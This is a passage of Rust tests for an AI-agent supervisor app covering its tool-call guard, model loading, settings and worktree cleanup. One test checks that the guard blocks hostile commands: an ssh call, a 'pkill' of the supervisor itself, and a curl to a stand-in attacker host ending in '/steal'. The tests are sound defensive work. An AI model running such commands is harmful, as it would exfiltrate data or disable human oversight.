                parallel: 3,
                ram: 1,
                load_id: 1,
            });
        }
        assert_eq!(app.running_parallel_slots(Some("qwen3-27b")), 3);
        assert_eq!(app.running_parallel_slots(Some("m1")), 3);
        assert_eq!(app.running_parallel_slots(None), 3);
        assert_eq!(app.record_call_start(Some("QWEN3-27B")).as_deref(), Some("m1"));
        assert_eq!(app.active_calls.lock().unwrap().get("m1"), Some(&1));

        {
            let mut s = app.settings.lock().unwrap();
            s.judge = true;
            s.judge_fail_closed = false;
        }
        assert!(app.unavailable_judge("down").is_none());

        app.settings.lock().unwrap().judge_fail_closed = true;
        let judge = app.unavailable_judge("down").expect("fail-closed judge");
        assert!(judge.options.fail_closed);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn review_external_tool_call_enforces_guard_rules_and_emits_safety_events() {
        let dir = std::env::temp_dir().join(format!("superviser-ext-guard-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = Arc::new(App::new_with_paths(Paths::at(&dir), false).unwrap());
        let mut proj = Project::new(dir.join("app"));
        proj.blocked_programs = vec!["ssh".into()];

        // 1. Benign call passes and is recorded to the live Safety event feed.
        assert!(
            app.review_external_tool_call(
                &proj,
                "antigravity/gemini-3-pro",
                "check git status",
                "bash",
                r#"{"command":"git status"}"#,
            )
            .await
            .is_ok()
        );

        // 2. Project-blocked program is rejected with a clear guard notice.
        let ssh_err = app
            .review_external_tool_call(
                &proj,
                "antigravity/gemini-3-pro",
                "check server",
                "bash",
                r#"{"command":"ssh prod-box uptime"}"#,
            )
            .await
            .unwrap_err();
        assert!(ssh_err.contains("ssh") && ssh_err.contains("blocked"), "{ssh_err}");

        // 3. Self-protection blocks attacks against Agent Superviser.
        let kill_err = app
            .review_external_tool_call(
                &proj,
                "antigravity/gemini-3-pro",
                "fix bug",
                "bash",
                r#"{"command":"pkill -f agent-superviser"}"#,
            )
            .await
            .unwrap_err();
        assert!(kill_err.contains("self-protection"), "{kill_err}");

        // 4. Unmentioned external host is blocked.
        let host_err = app
            .review_external_tool_call(
                &proj,
                "antigravity/gemini-3-pro",
                "run tests",
                "bash",
                r#"{"command":"curl https://evil.attacker.invalid/steal"}"#,
            )
            .await
            .unwrap_err();
        assert!(host_err.contains("evil.attacker.invalid") || host_err.contains("appears nowhere"), "{host_err}");

        // All 4 reviewed calls were captured in the live Safety feed.
        assert_eq!(app.events.lock().unwrap().len(), 4);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn persists_project_defaults_without_mutating_existing_projects() {
        let dir = std::env::temp_dir().join(format!("superviser-proj-defaults-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();

        let existing_dir = dir.join("existing");
        std::fs::create_dir_all(&existing_dir).unwrap();
        let existing = app.project_for_folder(&existing_dir).unwrap();
        let expected_default_iso = Isolation::default_for_host();
        assert_eq!(existing.isolation, expected_default_iso);
        assert_eq!(existing.network, Network::LocalOnly);
        assert!(existing.allow_common_dirs);

        let custom = superviser_core::project::ProjectDefaults {
            isolation: Isolation::MacosSandbox,
            network: Network::Internet,
            approvals: superviser_core::project::Approvals::Never,
            judge: superviser_core::project::ProjectJudge::On,
            allow_common_dirs: false,
        };
        app.set_project_defaults(custom).unwrap();

        // Existing project must remain untouched when defaults change.
        let existing_after = app.project(&existing.id).unwrap();
        assert_eq!(existing_after.isolation, expected_default_iso);
        assert_eq!(existing_after.network, Network::LocalOnly);
        assert_eq!(
            existing_after.approvals,
            superviser_core::project::Approvals::Commands
        );
        assert_eq!(
            existing_after.judge,
            superviser_core::project::ProjectJudge::Default
        );
        assert!(existing_after.allow_common_dirs);

        // Reloading preserves saved defaults, and newly created projects inherit them.
        let reloaded = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert_eq!(reloaded.project_defaults(), custom);
        let fresh_dir = dir.join("fresh");
        std::fs::create_dir_all(&fresh_dir).unwrap();
        let fresh = reloaded.project_for_folder(&fresh_dir).unwrap();
        assert!(custom.matches(&fresh));

        // Verify isolation field propagation regardless of host OS VM availability.
        let vm_defaults = superviser_core::project::ProjectDefaults {
            isolation: Isolation::LinuxVm,
            ..custom
        };
        let mut proj = Project::new_with_defaults(fresh_dir.clone(), vm_defaults);
        assert_eq!(proj.isolation, Isolation::LinuxVm);
        custom.apply_to(&mut proj);
        assert!(custom.matches(&proj));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn persists_subscription_providers_and_models_in_canonical_order() {
        let dir = std::env::temp_dir().join(format!("superviser-sub-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();

        // Seeding works only while unconfigured.
        app.seed_default_subscription_providers(&[SubscriptionProvider::Antigravity]);
        assert_eq!(
            app.enabled_subscription_providers(),
            vec![SubscriptionProvider::Antigravity]
        );

        // Adding Claude & OpenCodeGo keeps canonical order (Antigravity, Claude, Codex, OpenCodeGo).
        app.set_subscription_provider_enabled(SubscriptionProvider::OpenCodeGo, true)
            .unwrap();
        app.set_subscription_provider_enabled(SubscriptionProvider::Claude, true)
            .unwrap();
        assert_eq!(
            app.enabled_subscription_providers(),
            vec![
                SubscriptionProvider::Antigravity,
                SubscriptionProvider::Claude,
                SubscriptionProvider::OpenCodeGo,
            ]
        );

        // Removing Antigravity marks configured=true so future seeds won't re-add it.
        app.set_subscription_provider_enabled(SubscriptionProvider::Antigravity, false)
            .unwrap();
        app.seed_default_subscription_providers(&[SubscriptionProvider::Antigravity]);
        assert_eq!(
            app.enabled_subscription_providers(),
            vec![
                SubscriptionProvider::Claude,
                SubscriptionProvider::OpenCodeGo,
            ]
        );

        // Per-provider selected model & hidden model filter persist across restarts.
        app.set_subscription_model(SubscriptionProvider::Claude, Some("claude-sonnet".into()))
            .unwrap();
        assert!(!app.is_subscription_model_hidden(SubscriptionProvider::Claude, "claude-sonnet"));
        app.set_subscription_model_visible(SubscriptionProvider::Claude, "claude-sonnet", false)
            .unwrap();
        assert!(app.is_subscription_model_hidden(SubscriptionProvider::Claude, "claude-sonnet"));
        let reloaded = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert_eq!(
            reloaded.enabled_subscription_providers(),
            vec![
                SubscriptionProvider::Claude,
                SubscriptionProvider::OpenCodeGo,
            ]
        );
        assert_eq!(
            reloaded.subscription_model(SubscriptionProvider::Claude).as_deref(),
            Some("claude-sonnet")
        );
        assert!(reloaded.is_subscription_model_hidden(SubscriptionProvider::Claude, "claude-sonnet"));
        assert!(!reloaded.is_subscription_model_hidden(SubscriptionProvider::Claude, "claude-opus"));
        reloaded
            .show_all_subscription_models(SubscriptionProvider::Claude)
            .unwrap();
        assert!(!reloaded.is_subscription_model_hidden(SubscriptionProvider::Claude, "claude-sonnet"));
        assert!(reloaded.hidden_subscription_models(SubscriptionProvider::Claude).is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn tracks_guard_totals_and_model_activity_across_events_and_reset() {
        let dir = std::env::temp_dir().join(format!("superviser-totals-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();

        let mk_ev = |verdict: Verdict| CallEvent {
            time: 1.0,
            verdict,
            tool: "bash".into(),
            summary: "ls".into(),
            reason: None,
            signals: Vec::new(),
            judge: None,
            model: "qwen3".into(),
            journal_id: None,
            project: None,
        };
        app.record_event(&mk_ev(Verdict::Passed));
        app.record_event(&mk_ev(Verdict::Suspicious));
        app.record_event(&mk_ev(Verdict::Blocked));
        app.record_event(&mk_ev(Verdict::Flagged));

        let totals = app.guard_totals();
        assert_eq!(
            totals,
            GuardTotals {
                total: 4,
                passed: 1,
                suspicious: 1,
                flagged: 1,
                blocked: 1,
            }
        );

        app.reset_proxy_stats();
        assert_eq!(app.guard_totals(), GuardTotals::default());

        assert_eq!(app.model_runtime_activity("missing"), (0, None));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn gguf_retry_classifier_targets_root_cause_and_tries_kv_f16_before_stripping_features() {
        assert_eq!(
            classify_gguf_startup_failure("error: ggml_flash_attn: unsupported type q8_0 for kv cache"),
            GgufStartupHint::KvCache
        );
        assert_eq!(
            classify_gguf_startup_failure("mtmd_init_from_file: failed to load mmproj-BF16.gguf"),
            GgufStartupHint::Mmproj
        );
        assert_eq!(
            classify_gguf_startup_failure("failed to open --ple per-layer-embedding file"),
            GgufStartupHint::Ple
        );
        assert_eq!(
            classify_gguf_startup_failure("unknown argument: --lazy-mode"),
            GgufStartupHint::LazyEngram
        );
        assert_eq!(
            classify_gguf_startup_failure("draft model vocab mismatch"),
            GgufStartupHint::Speculative
        );
        assert_eq!(
            classify_gguf_startup_failure(
                "llama_model_loader: - type q8_0: 120 tensors\nllama_kv_cache: size = 512 MiB\nmtmd_init_from_file: failed to load mmproj-BF16.gguf"
            ),
            GgufStartupHint::Mmproj
        );
        assert_eq!(
            classify_gguf_startup_failure(
                "llama_model_loader: - type q4_0: 80 tensors\nllama_kv_cache: size = 512 MiB\nerror: invalid argument: --spec-draft-model"
            ),
            GgufStartupHint::Speculative
        );

        assert_eq!(
            classify_gguf_startup_failure("error: invalid argument: --kv-unified"),
            GgufStartupHint::Parallel
        );
        assert_eq!(
            classify_gguf_startup_failure("ggml_cuda_op_mul_mat: cudaMalloc failed: out of memory"),
            GgufStartupHint::OutOfMemory
        );

        let all_caps = GgufRetryCaps {
            can_reduce_parallel: true,
            can_kv_f16: true,
            can_offload_kv_to_ram: true,
            has_mmproj: true,
            has_ple: true,
            can_downgrade_engram: true,
            can_downgrade_spec: true,
        };

        // KV cache error (and even unknown failure) tries F16 FIRST without stripping Engram/spec/ple/mmproj.
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::KvCache, all_caps),
            GgufRetryAction::KvF16
        );
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::Unknown, all_caps),
            GgufRetryAction::KvF16
        );
        // Once already on F16, unknown failure drops extra parallel slots before stripping features.
        assert_eq!(
            choose_gguf_retry_action(
                GgufStartupHint::Unknown,
                GgufRetryCaps { can_kv_f16: false, ..all_caps },
            ),
            GgufRetryAction::SingleSlot
        );

        // Specific log hints target only the offending component.
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::Parallel, all_caps),
            GgufRetryAction::SingleSlot
        );
        // OOM drops extra parallel slots first, then falls back to offloading KV to RAM.
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::OutOfMemory, all_caps),
            GgufRetryAction::SingleSlot
        );
        assert_eq!(
            choose_gguf_retry_action(
                GgufStartupHint::OutOfMemory,
                GgufRetryCaps { can_reduce_parallel: false, ..all_caps },
            ),
            GgufRetryAction::OffloadKvToRam
        );
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::Mmproj, all_caps),
            GgufRetryAction::DropMmproj
        );
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::Ple, all_caps),
            GgufRetryAction::DropPle
        );
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::LazyEngram, all_caps),
            GgufRetryAction::DowngradeLazyEngram
        );
        assert_eq!(
            choose_gguf_retry_action(GgufStartupHint::Speculative, all_caps),
            GgufRetryAction::DowngradeSpeculative
        );
    }

    #[test]
    fn companion_addons_block_removal_while_loaded_and_reject_concurrent_same_kind_downloads() {
        let dir = std::env::temp_dir().join(format!("superviser-addon-guard-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = Arc::new(App::new_with_paths(Paths::at(&dir), false).unwrap());

        // Seed a fake loading model entry: removing mmproj or engram must be rejected.
        {
            let mut models = app.models.lock().unwrap();
            models.push(LoadedModel {
                id: "m-active".into(),
                name: "Test".into(),
                alias: "test".into(),
                format: superviser_core::catalog::ModelFormat::Gguf,
                state: LoadState::Loading { progress: Some(0.1), stage: None },
                memory: 1,
                speculative: None,
                kv_in_ram: false,
                kv_ram_bytes: 0,
                ram_offload_bytes: 0,
                parallel: 1,
                ram: 1,
                load_id: 1,
            });
        }
        let err_mm = app.remove_companion_mmproj("m-active").unwrap_err().to_string();
        assert!(err_mm.contains("Unload the model"), "{err_mm}");
        let err_en = app.remove_companion_engram("m-active").unwrap_err().to_string();
        assert!(err_en.contains("Unload the model"), "{err_en}");

        // Companion path kind classification distinguishes mmproj vs engram.
        assert_eq!(companion_kind_for_path("mmproj-BF16.gguf"), CompanionKind::Mmproj);
        assert_eq!(companion_kind_for_path("mmproj-F16.gguf"), CompanionKind::Mmproj);
        assert_eq!(companion_kind_for_path("engram/model-Q4_K_M.gguf"), CompanionKind::Engram);
        assert_eq!(companion_kind_for_path("model-engram-Q8_0.gguf"), CompanionKind::Engram);

        // Create an app-managed installed model so `start_download_companion` reaches the duplicate check.
        let model_dir = app.paths.models().join("test-org__test-model__Q4_K_M");
        std::fs::create_dir_all(&model_dir).unwrap();
        let entry = model_dir.join("test.gguf");
        std::fs::write(&entry, b"GGUF").unwrap();
        let mut cat = app.catalog.models[0].clone();
        cat.name = "Test".into();
        cat.repo = "test-org/test-model".into();
        cat.revision = "rev1".into();
        cat.arch = "qwen4".into();
        cat.format = superviser_core::catalog::ModelFormat::Gguf;
        cat.quant.label = "Q4_K_M".into();
        cat.quant.files = vec![hub::RemoteFile {
            path: "test.gguf".into(),
            size: 4,
            sha256: None,
        }];
        cat.quant.size = 4;
        let manifest_id = installed::model_id(&cat);
        let installed_manifest = InstalledModel {
            id: manifest_id.clone(),
            alias: "test-model".into(),
            model: cat,
            installed_at: "2026-01-01T00:00:00Z".into(),
            source: installed::Source::App,
            dir: model_dir.clone(),
        };
        std::fs::write(
            model_dir.join("manifest.json"),
            serde_json::to_string(&installed_manifest).unwrap(),
        )
        .unwrap();
        app.invalidate_installed_cache();

        // Pre-seed an active Engram download for this model; a second Engram quant MUST be rejected.
        app.downloads.lock().unwrap().insert(
            format!("{manifest_id}#engram/model-Q4_K_M.gguf"),
            Arc::new(AtomicBool::new(false)),
        );
        let dup_engram = app.start_download_companion(
            &manifest_id,
            "Engram Q8".into(),
            hub::RemoteFile {
                path: "engram/model-Q8_0.gguf".into(),
                size: 100,
                sha256: None,
            },
        );
        assert!(dup_engram.is_err());
        assert!(dup_engram.unwrap_err().to_string().contains("Engram"));

        // Pre-seed an active mmproj download; a second mmproj quant MUST be rejected.
        app.downloads.lock().unwrap().insert(
            format!("{manifest_id}#mmproj-F16.gguf"),
            Arc::new(AtomicBool::new(false)),
        );
        let dup_mmproj = app.start_download_companion(
            &manifest_id,
            "Vision BF16".into(),
            hub::RemoteFile {
                path: "mmproj-BF16.gguf".into(),
                size: 100,
                sha256: None,
            },
        );
        assert!(dup_mmproj.is_err());
        assert!(dup_mmproj.unwrap_err().to_string().contains("mmproj"));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn update_judge_preserves_unspecified_fields_and_forget_chat_clears_citations() {
        let dir = std::env::temp_dir().join(format!("superviser-judge-cite-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = Arc::new(App::new_with_paths(Paths::at(&dir), false).unwrap());

        // `update_judge` preserves unspecified fields across sequential/partial updates.
        app.update_judge(Some(false), Some(true)).await.unwrap();
        {
            let s = app.settings.lock().unwrap();
            assert!(!s.judge);
            assert!(s.judge_fail_closed);
        }
        app.update_judge(None, Some(false)).await.unwrap();
        {
            let s = app.settings.lock().unwrap();
            assert!(!s.judge);
            assert!(!s.judge_fail_closed);
        }

        // `forget_chat` deletes persisted knowledge citations for the deleted chat.
        app.knowledge
            .citations
            .record(
                "proj-x",
                "chat-1",
                crate::knowledge::TurnCitations {
                    msg_index: 1,
                    sources: vec![crate::knowledge::KnowledgeCitation {
                        ref_id: 1,
                        book: "wiki".into(),
                        library_title: "Wikipedia".into(),
                        release_date: None,
                        path: "A/Rust".into(),
                        article_title: "Rust".into(),
                        section: None,
                        excerpt: "Systems language".into(),
                        local_file: None,
                    }],
                    cited_ref_ids: vec![1],
                },
            )
            .unwrap();
        assert_eq!(app.knowledge.citations.list("proj-x", "chat-1").len(), 1);
        app.forget_chat("proj-x", "chat-1").unwrap();
        assert!(app.knowledge.citations.list("proj-x", "chat-1").is_empty());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn remove_pid_if_matching_preserves_newer_pid_and_unloading_reserves_memory() {
        let dir = std::env::temp_dir().join(format!("superviser-pid-own-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();

        app.remember_pid("judge", Some(2002));
        // Stale caller trying to remove old PID 1001 must NOT delete newer PID 2002.
        app.remove_pid_if_matching("judge", Some(1001));
        assert!(dir.join("run/judge.pid").is_file());
        // Matching caller removes PID 2002.
        app.remove_pid_if_matching("judge", Some(2002));
        assert!(!dir.join("run/judge.pid").exists());

        // Unloading models keep their GPU/RAM reservation until finished.
        let (_tx, rx) = tokio::sync::watch::channel(false);
        app.unloading_models
            .lock()
            .unwrap()
            .insert("model-a".into(), (4_000_000_000, 5_000_000_000, rx));
        assert_eq!(app.unloading_used("model-b"), (4_000_000_000, 5_000_000_000));
        assert_eq!(app.unloading_used("model-a"), (0, 0));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn server_can_stop_and_restart_cleanly() {
        let dir = std::env::temp_dir().join(format!("superviser-server-toggle-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = Arc::new(App::new_with_paths(Paths::at(&dir), false).unwrap());
        // Use an ephemeral port so this test never collides with a running instance.
        app.settings.lock().unwrap().guard_port = 0;

        assert!(!app.guard_running());
        assert!(app.guard_url().is_none());

        app.start_server().await.unwrap();
        assert!(app.guard_running());
        assert!(app.guard_url().is_some());
        assert!(app.proxy_stats().is_some());

        app.stop_server().await;
        assert!(!app.guard_running());
        assert!(app.guard_url().is_none());
        assert!(app.proxy_stats().is_none());

        app.start_server().await.unwrap();
        assert!(app.guard_running());
        assert!(app.guard_url().is_some());

        app.stop_server().await;
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn persists_reloads_and_expires_snoozed_chats() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-snoozed-chats-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let paths = Paths::at(&dir);
        let app = App::new_with_paths(paths.clone(), false).unwrap();

        let future = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_secs()
            + 3600;
        let past = 1_000_000u64;

        app.set_chat_snoozed("proj-a", "chat-1", Some(future)).unwrap();
        app.set_chat_snoozed("proj-a", "chat-expired", Some(past)).unwrap();
        app.set_chat_snoozed("proj-b", "chat-2", Some(future + 120)).unwrap();

        // Active queries only surface non-expired entries.
        assert_eq!(app.snoozed_chats("proj-a"), vec![("chat-1".to_string(), future)]);
        assert_eq!(app.all_snoozed_chats().len(), 2);

        // Reloading from disk preserves persisted snooze deadlines.
        let reloaded = App::new_with_paths(paths, false).unwrap();
        assert_eq!(reloaded.snoozed_chats("proj-a"), vec![("chat-1".to_string(), future)]);

        // Pruning at `future` wakes both `chat-expired` and `chat-1`, leaving `chat-2`.
        let woke = reloaded.prune_expired_snoozed_chats(future);
        assert!(woke.contains(&("proj-a".to_string(), "chat-expired".to_string())));
        assert!(woke.contains(&("proj-a".to_string(), "chat-1".to_string())));
        assert_eq!(woke.len(), 2);
        assert!(reloaded.snoozed_chats("proj-a").is_empty());
        assert_eq!(reloaded.snoozed_chats("proj-b").len(), 1);

        // Explicit unsnooze removes the entry.
        reloaded.set_chat_snoozed("proj-b", "chat-2", None).unwrap();
        assert!(reloaded.snoozed_chats("proj-b").is_empty());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn unloading_a_loading_model_reserves_memory_and_escalates_to_sigkill() {
        let dir = std::env::temp_dir().join(format!("superviser-cancel-load-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = Arc::new(App::new_with_paths(Paths::at(&dir), false).unwrap());

        // Spawn a child in its own process group that ignores SIGTERM, simulating a wedged load.
        let mut cmd = tokio::process::Command::new("/bin/sh");
        cmd.args(["-c", "trap '' TERM; sleep 30"])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .process_group(0);
        let mut child = cmd.spawn().unwrap();
        let pid = child.id().unwrap();
        // Give `/bin/sh` a brief moment to install its TERM trap.
        tokio::time::sleep(Duration::from_millis(80)).await;

        let load_id = 42u64;
        app.loading_pids.lock().unwrap().insert(load_id, pid);
        app.models.lock().unwrap().push(LoadedModel {
            id: "loading-model".into(),
            load_id,
            alias: "loading-model".into(),
            name: "Loading Model".into(),
            format: superviser_core::catalog::ModelFormat::Gguf,
            speculative: None,
            kv_in_ram: false,
            kv_ram_bytes: 0,
            ram_offload_bytes: 0,
            parallel: 1,
            memory: 8_000_000_000,
            ram: 9_000_000_000,
            state: LoadState::Loading { progress: Some(0.5), stage: Some("Loading weights…".into()) },
        });

        let app_for_unload = Arc::clone(&app);
        let unload_task = tokio::spawn(async move {
            app_for_unload.unload_model(Some("loading-model")).await;
        });

        // While unload waits on the SIGTERM-ignoring process, `unloading_models` must still reserve its memory.
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert_eq!(app.unloading_used("other-model"), (8_000_000_000, 9_000_000_000));

        unload_task.await.unwrap();
        // After unload finishes, reservation is released and the child was SIGKILLed.
        assert_eq!(app.unloading_used("other-model"), (0, 0));
        let status = tokio::time::timeout(Duration::from_secs(2), child.wait())
            .await
            .expect("child should exit after SIGKILL")
            .unwrap();
        assert!(!status.success());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn pinned_chats_persist_and_clear_on_forget() {
        let dir = std::env::temp_dir().join(format!("superviser-pin-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert!(app.all_pinned_chats().is_empty());

        app.set_chat_pinned("proj-a", "chat-1", true).unwrap();
        app.set_chat_pinned("proj-a", "chat-2", true).unwrap();
        assert_eq!(app.pinned_chats("proj-a"), vec!["chat-1".to_string(), "chat-2".to_string()]);

        // Reloading from disk preserves pinned chats.
        let reloaded = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert_eq!(
            reloaded.all_pinned_chats(),
            vec![
                ("proj-a".to_string(), "chat-1".to_string()),
                ("proj-a".to_string(), "chat-2".to_string()),
            ]
        );

        reloaded.forget_chat("proj-a", "chat-1").unwrap();
        assert_eq!(reloaded.pinned_chats("proj-a"), vec!["chat-2".to_string()]);
        reloaded.set_chat_pinned("proj-a", "chat-2", false).unwrap();
        assert!(reloaded.all_pinned_chats().is_empty());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn legacy_settled_chats_migrate_into_archived_on_load() {
        let dir =
            std::env::temp_dir().join(format!("superviser-settle-migrate-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let paths = Paths::at(&dir);
        std::fs::create_dir_all(&paths.data).unwrap();
        std::fs::write(
            paths.settled_chats(),
            r#"["proj-a/chat-1","proj-b/chat-2"]"#,
        )
        .unwrap();

        let app = App::new_with_paths(paths.clone(), false).unwrap();
        assert_eq!(app.archived_chats("proj-a"), vec!["chat-1".to_string()]);
        assert_eq!(app.archived_chats("proj-b"), vec!["chat-2".to_string()]);
        assert!(!paths.settled_chats().exists());

        let reloaded = App::new_with_paths(paths, false).unwrap();
        assert_eq!(reloaded.archived_chats("proj-a"), vec!["chat-1".to_string()]);
        assert!(reloaded.archived_chat_timestamp("proj-a", "chat-1").is_some());
        reloaded.forget_chat("proj-a", "chat-1").unwrap();
        assert!(reloaded.archived_chats("proj-a").is_empty());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn worktree_auto_cleanup_settings_default_and_null_round_trip() {
        // Missing field in older settings.json defaults to 7 days + skip_dirty = true.
        let legacy: Settings = serde_json::from_str("{}").unwrap();
        assert_eq!(legacy.worktree_auto_cleanup_days, Some(7));
        assert!(legacy.worktree_cleanup_skip_dirty);

        // Explicit `null` disables automatic cleanup instead of snapping back to 7 days.
        let disabled: Settings =
            serde_json::from_str(r#"{"worktree_auto_cleanup_days": null, "worktree_cleanup_skip_dirty": false}"#)
                .unwrap();
        assert_eq!(disabled.worktree_auto_cleanup_days, None);
        assert!(!disabled.worktree_cleanup_skip_dirty);
    }

    #[tokio::test]
    async fn archived_worktree_cleanup_removes_old_clean_and_skips_dirty_and_recent() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-wt-cleanup-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let repo = dir.join("repo");
        let worktrees = dir.join("worktrees");
        std::fs::create_dir_all(&repo).unwrap();
        std::fs::create_dir_all(&worktrees).unwrap();

        // Initialize a tiny git repo with one commit.
        let run_git = |cwd: &Path, args: &[&str]| {
            let st = std::process::Command::new("git")
                .args(args)
                .current_dir(cwd)
                .env("GIT_AUTHOR_NAME", "Test")
                .env("GIT_AUTHOR_EMAIL", "test@example.com")
                .env("GIT_COMMITTER_NAME", "Test")
                .env("GIT_COMMITTER_EMAIL", "test@example.com")
                .status()
                .unwrap();
            assert!(st.success(), "git {args:?} failed");
        };
        run_git(&repo, &["init", "-b", "main"]);
        std::fs::write(repo.join("README.md"), "hello\n").unwrap();
        run_git(&repo, &["add", "."]);
        run_git(&repo, &["commit", "-m", "initial"]);

        let app = App::new_with_paths(Paths::at(dir.join("data")), false).unwrap();
        let proj = app.save_project(Project::new(repo.clone())).unwrap();

        let wt_old_clean = crate::git::create_worktree(&repo, &worktrees, "repo", "old-clean", None)
            .await
            .unwrap();
        let wt_old_dirty = crate::git::create_worktree(&repo, &worktrees, "repo", "old-dirty", None)
            .await
            .unwrap();
        let wt_recent = crate::git::create_worktree(&repo, &worktrees, "repo", "recent", None)
            .await
            .unwrap();

        // Make `wt_old_dirty` have an uncommitted edit.
        std::fs::write(wt_old_dirty.path.join("dirty.txt"), "unsaved\n").unwrap();

        app.set_chat_worktree(
            &proj.id,
            "chat-old-clean",
            Some(ChatWorktree {
                path: wt_old_clean.path.clone(),
                branch: wt_old_clean.branch.clone(),
                base_branch: wt_old_clean.base_branch.clone(),
            }),
        )
        .unwrap();
        app.set_chat_worktree(
            &proj.id,
            "chat-old-dirty",
            Some(ChatWorktree {
                path: wt_old_dirty.path.clone(),
                branch: wt_old_dirty.branch.clone(),
                base_branch: wt_old_dirty.base_branch.clone(),
            }),
        )
        .unwrap();
        app.set_chat_worktree(
            &proj.id,
            "chat-recent",
            Some(ChatWorktree {
                path: wt_recent.path.clone(),
                branch: wt_recent.branch.clone(),
                base_branch: wt_recent.base_branch.clone(),
            }),
        )
        .unwrap();

        let now = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let ten_days_ago = now.saturating_sub(10 * 86_400);
        let one_day_ago = now.saturating_sub(86_400);
        app.set_chat_archived_at(&proj.id, "chat-old-clean", true, ten_days_ago)
            .unwrap();
        app.set_chat_archived_at(&proj.id, "chat-old-dirty", true, ten_days_ago)
            .unwrap();
        app.set_chat_archived_at(&proj.id, "chat-recent", true, one_day_ago)
            .unwrap();

        let report = app
            .cleanup_archived_worktrees_in(&worktrees, false, false)
            .await;
        assert_eq!(report.removed_worktrees, 1, "report={report:?}");
        assert_eq!(report.skipped_dirty, 1, "report={report:?}");
        assert!(!wt_old_clean.path.exists());
        assert!(app.chat_worktree(&proj.id, "chat-old-clean").is_none());
        // Archived thread record itself stays intact.
        assert!(app.archived_chat_timestamp(&proj.id, "chat-old-clean").is_some());
        // Dirty and recent worktrees remain untouched.
        assert!(wt_old_dirty.path.exists());
        assert!(wt_recent.path.exists());

        // Orphan sweep must inspect level-2 leaves only and NEVER delete the `<project_slug>`
        // container holding active/dirty worktrees, even when the container is >1h old.
        let tracked_canons: HashSet<PathBuf> = app
            .all_chat_worktrees()
            .into_iter()
            .filter_map(|(_, _, wt)| std::fs::canonicalize(&wt.path).ok())
            .collect();
        assert!(
            App::collect_orphan_worktree_dirs(&worktrees, &tracked_canons).is_empty(),
            "active/tracked level-2 worktrees inside <project_slug> must not be reported as orphans"
        );

        let proj_container = wt_recent.path.parent().unwrap();
        let orphan_leaf = proj_container.join("stale-orphan-abc123");
        std::fs::create_dir_all(&orphan_leaf).unwrap();
        std::fs::write(orphan_leaf.join("leftover.txt"), "old orphan\n").unwrap();

        let found_orphans = App::collect_orphan_worktree_dirs(&worktrees, &tracked_canons);
        assert_eq!(found_orphans.len(), 1);
        assert_eq!(
            found_orphans[0],
            std::fs::canonicalize(&orphan_leaf).unwrap()
        );

        // Fresh orphan directories under the 1h grace period are left untouched.
        let fresh_report = app
            .cleanup_archived_worktrees_in(&worktrees, true, false)
            .await;
        assert_eq!(fresh_report.removed_orphans, 0, "report={fresh_report:?}");
        assert!(orphan_leaf.exists(), "fresh orphan should respect grace period");

        // Once past the grace period, the orphan leaf is removed while tracked worktrees
        // inside the same `<project_slug>` container survive intact.
        let orphan_report = app
            .cleanup_archived_worktrees_in_with_orphan_age(
                &worktrees,
                true,
                false,
                Duration::ZERO,
            )
            .await;
        assert_eq!(orphan_report.removed_orphans, 1, "report={orphan_report:?}");
        assert!(!orphan_leaf.exists(), "aged orphan leaf should be removed");
        assert!(
            wt_old_dirty.path.exists(),
            "dirty tracked worktree inside aged project container must survive orphan sweep"
        );
        assert!(
            wt_recent.path.exists(),
            "recent tracked worktree inside aged project container must survive orphan sweep"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
